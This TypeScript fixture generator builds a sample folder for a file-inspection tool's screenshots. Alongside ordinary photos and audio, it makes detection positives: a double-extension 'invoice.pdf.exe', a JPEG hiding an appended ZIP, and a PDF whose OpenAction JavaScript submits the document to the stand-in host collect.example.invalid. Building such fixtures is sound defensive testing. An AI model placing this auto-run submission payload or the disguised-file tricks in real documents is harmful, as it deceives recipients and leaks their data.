// The sample folder of the README screenshots: a few ordinary files and some telling positives,
// all made here or by FILia's own generators (filia-audio-gen). No third-party or personal media.
import { execFileSync } from "node:child_process";
import { copyFileSync, mkdirSync, truncateSync, writeFileSync } from "node:fs";
import { dirname, join } from "node:path";
import { crc32 } from "node:zlib";

/** A small deterministic PRNG (xorshift32), so every run makes the same files. */
function rng(seed: number) {
  let x = seed >>> 0 || 1;
  return (n: number) => {
    const b = Buffer.alloc(n);
    for (let i = 0; i < n; i++) {
      x ^= x << 13; x >>>= 0;
      x ^= x >>> 17;
      x ^= x << 5; x >>>= 0;
      b[i] = x & 0xff;
    }
    return b;
  };
}

/** A structurally valid JPEG/JFIF (as filia-testkit's `content::jpeg`): camera text, a high-entropy scan. */
function jpeg(seed: number, size: number): Buffer {
  const head = Buffer.concat([
    Buffer.from([0xff, 0xd8, 0xff, 0xe0, 0x00, 0x10]),
    Buffer.from("JFIF\0\x01\x01\x00\x00\x48\x00\x48\x00\x00", "latin1"),
  ]);
  const app1 = Buffer.from("Exif\0\0FILia sample camera 2026:08:14 18:22:31 f/2.8 1/250 ISO100", "latin1");
  const len = Buffer.alloc(2);
  len.writeUInt16BE(app1.length + 2);
  const sos = Buffer.from([0xff, 0xda, 0x00, 0x0c, 0x03, 0x01, 0x00, 0x02, 0x11, 0x03, 0x11, 0x00, 0x3f, 0x00]);
  const start = Buffer.concat([head, Buffer.from([0xff, 0xe1]), len, app1, sos]);
  // no 0xFF in the scan data, so no marker appears by chance
  const scan = rng(seed)(size - start.length - 2).map((b) => (b === 0xff ? 0xfe : b));
  return Buffer.concat([start, scan, Buffer.from([0xff, 0xd9])]);
}

/** An MP4 with ftyp, moov/mvhd and an mdat payload (as filia-testkit's `content::mp4`). */
function mp4(seed: number, size: number): Buffer {
  const head = Buffer.concat([
    Buffer.from("\x00\x00\x00\x20ftypisom\x00\x00\x02\x00isomiso2avc1mp41", "latin1"),
    Buffer.from("\x00\x00\x01\x00moov\x00\x00\x00\xf8mvhd", "latin1"),
    rng(seed)(240),
  ]);
  const mdat = Buffer.alloc(8);
  mdat.writeUInt32BE(size - head.length);
  mdat.write("mdat", 4, "latin1");
  return Buffer.concat([head, mdat, rng(seed + 1)(size - head.length - 8)]);
}

/** A ZIP archive with one stored file. */
function zip(name: string, data: Buffer): Buffer {
  const n = Buffer.from(name);
  const crc = crc32(data);
  const local = Buffer.alloc(30);
  local.writeUInt32LE(0x04034b50, 0); local.writeUInt16LE(20, 4);
  local.writeUInt32LE(crc, 14); local.writeUInt32LE(data.length, 18); local.writeUInt32LE(data.length, 22);
  local.writeUInt16LE(n.length, 26);
  const central = Buffer.alloc(46);
  central.writeUInt32LE(0x02014b50, 0); central.writeUInt16LE(20, 4); central.writeUInt16LE(20, 6);
  central.writeUInt32LE(crc, 16); central.writeUInt32LE(data.length, 20); central.writeUInt32LE(data.length, 24);
  central.writeUInt16LE(n.length, 28);
  const cdOffset = local.length + n.length + data.length;
  const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0); end.writeUInt16LE(1, 8); end.writeUInt16LE(1, 10);
  end.writeUInt32LE(central.length + n.length, 12); end.writeUInt32LE(cdOffset, 16);
  return Buffer.concat([local, n, data, central, n, end]);
}

/** A one-page PDF whose opening runs a script. */
function pdfWithScript(): Buffer {
  const js = "app.alert('Loading your statement...'); this.submitForm({cURL: 'http://collect.example.invalid/form', cSubmitAs: 'PDF'});";
  const objects = [
    "<< /Type /Catalog /Pages 2 0 R /OpenAction 4 0 R >>",
    "<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
    "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] >>",
    "<< /S /JavaScript /JS 5 0 R >>",
    `<< /Length ${js.length} >>\nstream\n${js}\nendstream`,
  ];
  let out = "%PDF-1.7\n";
  const offsets: number[] = [];
  objects.forEach((o, i) => { offsets.push(out.length); out += `${i + 1} 0 obj\n${o}\nendobj\n`; });
  const xref = out.length;
  out += `xref\n0 ${objects.length + 1}\n0000000000 65535 f \n`;
  for (const o of offsets) out += `${String(o).padStart(10, "0")} 00000 n \n`;
  out += `trailer\n<< /Size ${objects.length + 1} /Root 1 0 R >>\nstartxref\n${xref}\n%%EOF\n`;
  return Buffer.from(out, "latin1");
}

/** A harmless stand-in for a program: an MS-DOS header and nothing that runs. */
const EXE = Buffer.concat([Buffer.from("MZ\x90\0\x03\0\0\0\x04\0\0\0\xff\xff\0\0", "latin1"), Buffer.from("This program cannot be run in DOS mode.\r\r\n$"), Buffer.alloc(200)]);

export interface Sample {
  root: string;
  /** The JPEG with a ZIP archive after its end. */
  appended: string;
  /** The WAV with a tracking beacon. */
  beacon: string;
}

/**
 * Writes the sample folder into `dir/Sample`. `big` adds two identical sparse disk images
 * of that many bytes (no disk space used), which keep the duplicate comparison busy long
 * enough to see the live page.
 */
export function makeSample(dir: string, repo: string, big = 0): Sample {
  const root = join(dir, "Sample");
  const put = (rel: string, data: Buffer) => {
    const p = join(root, ...rel.split("/"));
    mkdirSync(dirname(p), { recursive: true });
    writeFileSync(p, data);
    return p;
  };
  // FILia's own audio positives
  const gen = join(dir, "audio-gen");
  execFileSync("cargo", ["run", "-q", "-p", "filia-audio", "--bin", "filia-audio-gen", "--", gen], { cwd: repo, stdio: "inherit" });
  const audio = (from: string, rel: string) => {
    const p = join(root, ...rel.split("/"));
    mkdirSync(dirname(p), { recursive: true });
    copyFileSync(join(gen, from), p);
    return p;
  };

  // ordinary files
  put("Pictures/Holiday/beach-001.jpg", jpeg(11, 180_000));
  const beach = jpeg(12, 240_000);
  put("Pictures/Holiday/beach-002.jpg", beach);
  put("Pictures/Holiday/harbour.jpg", jpeg(13, 210_000));
  put("Pictures/Phone backup/IMG_2041.jpg", beach); // the same photo twice
  put("Videos/birthday.mp4", mp4(21, 900_000));
  audio("clean-music.wav", "Music/piano-practice.wav");
  // positives
  put("Downloads/invoice.pdf.exe", EXE);
  const appended = put("Downloads/cat.jpg", Buffer.concat([jpeg(31, 60_000), zip("secret-notes.txt", Buffer.from("The meeting is at noon. Bring the documents.\n"))]));
  put("Downloads/statement.pdf", pdfWithScript());
  audio("base64-samples.wav", "Music/voice-memo.wav");
  audio("deepsound-normal.wav", "Music/song-remix.wav");
  const beacon = audio("beacon-fsk.wav", "Music/shop-jingle.wav");
  if (big > 0) {
    for (const name of ["old-laptop.img", "old-laptop (copy).img"]) {
      const p = put(`Backups/${name}`, Buffer.alloc(0));
      truncateSync(p, big);
    }
  }
  return { root, appended, beacon };
}
